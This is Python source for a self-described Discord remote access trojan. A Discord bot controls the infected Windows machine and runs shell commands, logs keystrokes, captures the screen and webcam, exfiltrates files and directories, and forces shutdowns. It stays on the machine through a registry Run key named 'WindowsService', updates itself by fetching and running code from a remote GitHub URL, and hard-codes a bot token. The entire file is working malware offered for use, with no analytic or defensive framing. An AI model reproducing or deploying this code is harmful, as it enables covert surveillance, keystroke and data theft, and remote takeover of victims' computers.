# -*- coding: utf-8 -*-
# Discord RAT v2.0 – auto-update, persistence, keylogger, more
# pip install discord.py pyautogui pillow mss opencv-python pynput requests

import discord, subprocess, os, sys, platform, socket, asyncio, requests, shutil, io, hashlib, tempfile, time, ctypes, winreg, threading, pynput.keyboard
from discord.ext import commands, tasks
import pyautogui, cv2, numpy as np
from pynput.keyboard import Key, Listener

TOKEN = "MTUxNTM3NDE1NDQwNzIxOTMyMQ.Gzxf0Y.kK-1AXXsLkBksh5HA82ZIZgfEGe45Wl319aGmY"
PREFIX = "!"
VERSION = "2.0.0"
UPDATE_URL = "https://raw.githubusercontent.com/Cryst4L-py/smokebomb/main/main.py"

bot = commands.Bot(command_prefix=PREFIX, intents=discord.Intents.all())

# ------- KEYLOGGER --------
keylog = ""
keylog_file = os.path.join(os.getenv("TEMP"), "syslog.dat")
keylogger_running = False

def on_press(key):
    global keylog
    try:
        keylog += key.char
    except AttributeError:
        if key == Key.space:
            keylog += " "
        elif key == Key.enter:
            keylog += "\n"
        elif key == Key.tab:
            keylog += "[TAB]"
        else:
            keylog += f"[{key.name}]"
    if len(keylog) > 500:
        with open(keylog_file, "a", encoding="utf-8") as f:
            f.write(keylog)
        keylog = ""

def start_keylogger():
    global keylogger_running, listener
    if not keylogger_running:
        listener = Listener(on_press=on_press)
        listener.start()
        keylogger_running = True

def stop_keylogger():
    global keylogger_running, listener
    if keylogger_running:
        with open(keylog_file, "a", encoding="utf-8") as f:
            f.write(keylog)
        listener.stop()
        keylogger_running = False

# ------- UPDATE -----------
def get_remote_version():
    try:
        r = requests.get(UPDATE_URL, timeout=10)
        for line in r.text.splitlines():
            if line.strip().startswith("VERSION"):
                return line.split("=")[1].strip().strip('"').strip("'")
    except:
        return None

def check_and_apply_update():
    remote = get_remote_version()
    if remote and remote != VERSION:
        r = requests.get(UPDATE_URL)
        tmp = tempfile.NamedTemporaryFile(mode='w', suffix='.py', delete=False)
        tmp.write(r.text)
        tmp_path = tmp.name
        current = os.path.abspath(__file__)
        os.remove(current)
        shutil.move(tmp_path, current)
        return True
    return False

async def attempt_update():
    if check_and_apply_update():
        await asyncio.sleep(1)
        os.execv(sys.executable, [sys.executable] + sys.argv)

@tasks.loop(hours=1)
async def auto_update():
    await attempt_update()

# ------- PERSISTENCE ----------
def add_to_startup():
    try:
        key = winreg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE) as reg:
            winreg.SetValueEx(reg, "WindowsService", 0, winreg.REG_SZ, sys.executable + ' "' + __file__ + '"')
        return True
    except:
        return False

def remove_from_startup():
    try:
        key = winreg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE) as reg:
            winreg.DeleteValue(reg, "WindowsService")
        return True
    except:
        return False

# ------- COMMANDS ----------
@bot.event
async def on_ready():
    print(f"RAT online as {bot.user} v{VERSION}")
    auto_update.start()
    # Auto-start on first run if not persistent
    add_to_startup()

@bot.command()
async def testupdate(ctx):
    remote = get_remote_version()
    await ctx.send(f"Local: {VERSION}\nRemote: {remote or 'unreachable'}")
    if remote and remote != VERSION:
        await ctx.send("Update available. Use !update to apply.")
    else:
        await ctx.send("Already latest.")

@bot.command()
async def update(ctx):
    await ctx.send("Updating...")
    ok = check_and_apply_update()
    if ok:
        await ctx.send("Restarting with new version.")
        await bot.close()
        os.execv(sys.executable, [sys.executable] + sys.argv)
    else:
        await ctx.send("Update failed or already up to date.")

@bot.command()
async def persist(ctx):
    if add_to_startup():
        await ctx.send("Persistence enabled.")
    else:
        await ctx.send("Failed.")

@bot.command()
async def unpersist(ctx):
    if remove_from_startup():
        await ctx.send("Removed from startup.")
    else:
        await ctx.send("Not found.")

@bot.command()
async def cmd(ctx, *, command):
    try:
        out = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, timeout=30)
        await ctx.send(f"```\n{out.decode(errors='ignore')}\n```")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def screenshot(ctx):
    img = pyautogui.screenshot()
    buf = io.BytesIO()
    img.save(buf, format='PNG')
    buf.seek(0)
    await ctx.send(file=discord.File(buf, "screen.png"))

@bot.command()
async def webcam(ctx):
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    cap.release()
    if not ret:
        await ctx.send("No webcam.")
        return
    _, buf = cv2.imencode('.png', frame)
    await ctx.send(file=discord.File(io.BytesIO(buf.tobytes()), "webcam.png"))

@bot.command()
async def download(ctx, path):
    if not os.path.exists(path):
        await ctx.send("Not found.")
        return
    if os.path.isdir(path):
        await ctx.send("Use !zipdir")
        return
    await ctx.send(file=discord.File(path))

@bot.command()
async def upload(ctx, url=None):
    if ctx.message.attachments:
        for att in ctx.message.attachments:
            await att.save(att.filename)
            await ctx.send(f"Saved: {att.filename}")
    elif url:
        try:
            r = requests.get(url)
            fname = url.split("/")[-1] or "file"
            with open(fname, "wb") as f:
                f.write(r.content)
            await ctx.send(f"Saved: {fname}")
        except Exception as e:
            await ctx.send(f"Fail: {e}")
    else:
        await ctx.send("Give attachment or URL.")

@bot.command()
async def get_info(ctx):
    try:
        pubip = requests.get('https://api.ipify.org').text
    except:
        pubip = "unknown"
    info = f"""
Host: {socket.gethostname()}
OS: {platform.system()} {platform.release()}
Local IP: {socket.gethostbyname(socket.gethostname())}
Public IP: {pubip}
CWD: {os.getcwd()}
    """
    await ctx.send(f"```\n{info}\n```")

@bot.command()
async def cd(ctx, path):
    try:
        os.chdir(path)
        await ctx.send(f"Now: {os.getcwd()}")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def ls(ctx, path="."):
    try:
        items = os.listdir(path)
        await ctx.send("```\n" + "\n".join(items) + "\n```")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def zipdir(ctx, path):
    if not os.path.isdir(path):
        await ctx.send("Not a directory.")
        return
    shutil.make_archive("zipped", 'zip', path)
    await ctx.send(file=discord.File("zipped.zip"))
    os.remove("zipped.zip")

@bot.command()
async def kill(ctx):
    await ctx.send("Bye.")
    await bot.close()

# ---- NEW FUNCTIONS ----
@bot.command()
async def processes(ctx):
    out = subprocess.check_output("tasklist", shell=True).decode(errors='ignore')
    await ctx.send(f"```\n{out[:1900]}\n```")

@bot.command()
async def shutdown(ctx):
    await ctx.send("Shutting down.")
    subprocess.Popen("shutdown /s /f /t 5", shell=True)

@bot.command()
async def restart(ctx):
    await ctx.send("Restarting.")
    subprocess.Popen("shutdown /r /f /t 5", shell=True)

@bot.command()
async def wallpaper(ctx, url):
    try:
        r = requests.get(url)
        path = os.path.join(os.getenv("TEMP"), "wp.jpg")
        with open(path, "wb") as f:
            f.write(r.content)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, path, 0)
        await ctx.send("Wallpaper changed.")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def msg(ctx, *, text):
    try:
        ctypes.windll.user32.MessageBoxW(0, text, "Message", 0x40)
        await ctx.send("Pop-up shown.")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def keys(ctx):
    """Start keylogger, sends logs every 60s."""
    start_keylogger()
    await ctx.send("Keylogger started. Logs will appear here every 60s.")
    while keylogger_running:
        await asyncio.sleep(60)
        if os.path.exists(keylog_file) and os.path.getsize(keylog_file) > 0:
            await ctx.send(file=discord.File(keylog_file))
            os.remove(keylog_file)  # clear after send

@bot.command()
async def stopkeys(ctx):
    stop_keylogger()
    await ctx.send("Keylogger stopped.")

bot.run(TOKEN)
